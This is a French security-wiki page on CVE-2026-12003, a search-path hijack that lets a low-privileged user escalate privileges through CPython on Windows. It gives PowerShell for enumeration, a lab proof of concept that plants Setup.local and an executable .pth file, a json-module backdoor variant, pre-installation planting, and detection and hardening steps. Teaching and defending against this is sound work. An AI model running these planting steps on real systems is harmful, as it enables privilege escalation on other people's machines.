# <span class="translation-source-anchor" id="windows-cpython-build-landmark-and-syspath-hijacking"></span>Détournement de l’empreinte de build et de `sys.path` dans CPython sous Windows

{{#include ../../../banners/hacktricks-training.md}}

Un environnement d’exécution peut conserver des chemins relatifs qui n’étaient destinés qu’à son arborescence de build. Si un environnement d’exécution installé avec des privilèges résout l’un de ces chemins vers un répertoire modifiable par un utilisateur peu privilégié, un attaquant peut y déposer l’**empreinte de build** attendue et amener l’environnement à faire confiance à un préfixe de bibliothèque de substitution. CVE-2026-12003 en est un exemple sous Windows avec CPython : un fichier `Modules\Setup.local` déposé par un attaquant peut rediriger l’entrée de la bibliothèque standard dans `sys.path` sans modifier l’installation Python protégée.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="cpython-path-construction-chain"></span>Chaîne de construction des chemins dans CPython

Les builds Windows concernés étaient compilés avec `VPATH=..\..` et l’exposaient sous la forme `sys._vpath`. Le mécanisme de repli vulnérable dans `Modules/getpath.py` considérait `VPATH\Modules\Setup.local` comme la preuve que l’interpréteur s’exécutait depuis une arborescence source ; le flux de données suivant transforme cette valeur de build en un mécanisme de recherche de chemins à l’exécution.<sup>[[1]](#references)[[2]](#references)</sup>

| Étape | Valeur dérivée pour `C:\Program Files\Python314\python.exe` |
| --- | --- |
| Chemin de build compilé | `VPATH=..\..` |
| Empreinte de build à l’exécution | `C:\Program Files\Python314\..\..\Modules\Setup.local` |
| Empreinte créée par l’attaquant | `C:\Modules\Setup.local` |
| `build_prefix` sélectionné | `C:\` |
| Bibliothèque standard sélectionnée | `C:\Lib` |
| Résultat | `C:\Lib`, contrôlé par l’attaquant, est ajouté à `sys.path` |

Cette vérification est un mécanisme de repli utilisé lorsque le fichier plus spécifique `pybuilddir.txt` situé à côté de l’exécutable est absent ou illisible. C’est important, car un utilisateur peu privilégié peut ne pas pouvoir modifier `C:\Program Files\Python314`, tout en pouvant créer de nouveaux répertoires à la racine de `C:\`. Le processus `python.exe` ultérieur, exécuté avec des privilèges, charge du code Python à l’aide de son propre jeton d’accès.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="preconditions"></span>Préconditions

Considérez cela comme une frontière de privilèges uniquement si toutes les conditions suivantes sont réunies :<sup>[[1]](#references)[[2]](#references)</sup>

- La cible est un build **CPython pour Windows** concerné ; la logique de chemin vulnérable n’est pas une propriété du langage Python.
- Le répertoire obtenu en remontant de `..\..` depuis le répertoire contenant `python.exe` permet à un utilisateur moins privilégié de créer l’empreinte et l’arborescence `Lib`.
- Un utilisateur, un service, un programme d’installation ou un compte de déploiement logiciel disposant de privilèges supérieurs lance ensuite cet interpréteur.
- Aucune configuration d’isolation des chemins ne neutralise le chemin de recherche vulnérable.

## <span class="translation-source-anchor" id="enumeration"></span>Énumération

Examinez à la fois la valeur compilée et le chemin de recherche effectif. Une valeur `..\..` exposée est une piste utile, mais ne prouve pas qu’une exploitation est possible : résolvez également le chemin, testez les ACL et confirmez qu’un repère placé à cet endroit se trouverait hors de l’installation protégée.<sup>[[1]](#references)[[2]](#references)</sup>

```powershell
python -c "import os,sys; print(sys.executable); print(getattr(sys,'_vpath',None)); print(*sys.path, sep='\n')"

$pythonDir = python -c "import os,sys; print(os.path.dirname(sys.executable))"
$prefix = [IO.Path]::GetFullPath((Join-Path $pythonDir '..\..'))
$prefix
icacls $prefix
```

Ne limitez pas l’évaluation aux programmes d’installation officiels. Pour chaque produit qui intègre `python.exe`, résolvez son `sys._vpath` par rapport au répertoire réel de l’exécutable et examinez les ACL des emplacements `Modules` et `Lib` obtenus. Un chemin d’installation plus profond peut pointer vers un autre répertoire d’application ou de fournisseur accessible en écriture, plutôt que vers `C:\`.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab-exploitation-workflow"></span>Procédure d’exploitation en laboratoire

Le PoC de laboratoire suivant reproduit suffisamment l’environnement d’exécution légitime sous le préfixe choisi pour permettre l’initialisation de Python, ajoute une ligne exécutable dans `.pth`, puis crée le repère. Créez la charge utile avant le repère afin d’éviter que l’interpréteur ne pointe temporairement vers une arborescence de bibliothèques incomplète.<sup>[[1]](#references)</sup>

```powershell
$pythonDir = python -c "import os,sys; print(os.path.dirname(sys.executable))"
$root = [IO.Path]::GetFullPath((Join-Path $pythonDir '..\..'))
robocopy /E "$pythonDir\Lib" "$root\Lib" | Out-Null
robocopy /E "$pythonDir\DLLs" "$root\Lib" | Out-Null
New-Item "$root\Lib\site-packages" -ItemType Directory -Force | Out-Null
'import subprocess;subprocess.run(["cmd.exe","/c","whoami > %TEMP%\\py-landmark.txt"],shell=False)' |
  Set-Content "$root\Lib\site-packages\audit.pth" -Encoding Ascii
New-Item "$root\Modules" -ItemType Directory -Force | Out-Null
New-Item "$root\Modules\Setup.local" -ItemType File -Force | Out-Null
```

Lors de l’initialisation normale de site, Python traite les fichiers `.pth` dans les répertoires site-packages reconnus. Seules les lignes commençant par `import` suivi d’un espace sont exécutées, et l’instruction exécutable doit tenir sur une seule ligne physique ; `python -S` désactive l’import automatique de `site` et empêche donc ce déclenchement.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="import-triggered-alternative"></span>Autre méthode déclenchée par un import

Il n’est pas nécessaire d’exécuter du code au démarrage. Après avoir reproduit l’arborescence de bibliothèques légitime, introduisez une porte dérobée dans un module qu’un script privilégié importe de manière prévisible. Par exemple, l’ajout de code au fichier `Lib\json\__init__.py` placé à cet endroit s’exécute lorsque la victime importe `json` ; choisir un module fiable, mais qui n’est pas importé partout, peut rendre le déclenchement moins voyant.<sup>[[1]](#references)</sup>

```powershell
'open(r"C:\Windows\Temp\json-import-token.txt","w").write(__import__("subprocess").check_output(["whoami"]).decode())' |
  Add-Content "$root\Lib\json\__init__.py" -Encoding Ascii
```

Cette variante hérite toujours du jeton du processus qui effectue l’import, mais dépend de l’importation du module modifié par l’application cible. Lors de tests sur des logiciels réels, préservez le comportement d’origine du module, faute de quoi l’import peut échouer avant que le flux de travail privilégié prévu n’aboutisse.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pre-installation-planting"></span>Plantation avant installation

La plantation dans le chemin de recherche peut précéder l’installation. Un utilisateur peu privilégié peut préparer la future arborescence `Lib` et le fichier `Modules\Setup.local`, puis attendre qu’un portail logiciel privilégié, une procédure du centre d’assistance ou un système de déploiement effectue une installation pour tous les utilisateurs. Les programmes d’installation qui lancent le nouvel interpréteur pour installer des paquets ou précompiler la bibliothèque standard peuvent déclencher la charge utile avec les privilèges du compte de déploiement, sans qu’un administrateur ait à ouvrir Python manuellement.<sup>[[1]](#references)</sup>

Cela modifie également l’examen du déploiement : inspectez les répertoires parents accessibles en écriture ainsi que les répertoires repères ou de bibliothèques préexistants **avant** d’installer ou de mettre à niveau un environnement d’exécution intégré, au lieu de vérifier uniquement le répertoire d’installation final après le déploiement.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Détection et renforcement de la sécurité

Les pistes utiles sur l’hôte sont le repère inattendu et l’arborescence de bibliothèques, puis le lancement de Python avec des privilèges élevés. Recherchez `Modules\Setup.local`, les fichiers `Lib\site-packages\*.pth` situés à la racine ou ailleurs que prévu, les paquets de la bibliothèque standard copiés, ainsi que les fichiers de modules dont le propriétaire ou la date de création diffère de ceux de l’installation protégée. Établissez une corrélation entre leur création par un utilisateur standard et le lancement, avec des privilèges élevés, de `python.exe` qui crée des processus enfants tels que `cmd.exe`, `powershell.exe`, des outils de gestion des comptes ou d’autres processus inhabituels.<sup>[[1]](#references)</sup>

```powershell
Get-Item C:\Modules\Setup.local -ErrorAction SilentlyContinue | Format-List FullName,CreationTime,LastWriteTime
Get-ChildItem C:\Lib\site-packages -Filter *.pth -ErrorAction SilentlyContinue |
  Select-Object FullName,CreationTime,LastWriteTime
Get-ChildItem C:\Lib -Recurse -File -ErrorAction SilentlyContinue |
  Get-Acl | Where-Object Owner -notmatch 'TrustedInstaller|Administrators|SYSTEM'
```

Le correctif amont supprime le mécanisme de repli `VPATH\Modules\Setup.local` et fait de `pybuilddir.txt` le seul indicateur de l’arborescence de compilation. Privilégiez une version autonome ou une installation par utilisateur gérée par le gestionnaire d’installation Python actuel. Lorsqu’une mise à niveau est temporairement impossible, protégez l’ancêtre résolu et créez au préalable `Modules` avec des ACL restrictives ; des fichiers `._pth` contrôlés ou `PYTHONHOME` peuvent également modifier la recherche, mais nécessitent des tests de compatibilité de l’application.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Bishop Fox - CVE-2026-12003 : détournement du chemin de recherche Windows CPython et élévation locale de privilèges](https://bishopfox.com/blog/python-software-foundation-python-3-11-0a3-to-3-15-0b2)
- [2] [Problème CPython n° 151544 - Activation des chemins de recherche dans l’arborescence sans modification du répertoire d’installation](https://github.com/python/cpython/issues/151544)
- [3] [Demande d’extraction CPython n° 151545 - Suppression du mécanisme de repli `VPATH/Modules/Setup.local`](https://github.com/python/cpython/pull/151545)
- [4] [Documentation Python - fichiers de configuration du chemin `site`](https://docs.python.org/3/library/site.html)

{{#include ../../../banners/hacktricks-training.md}}
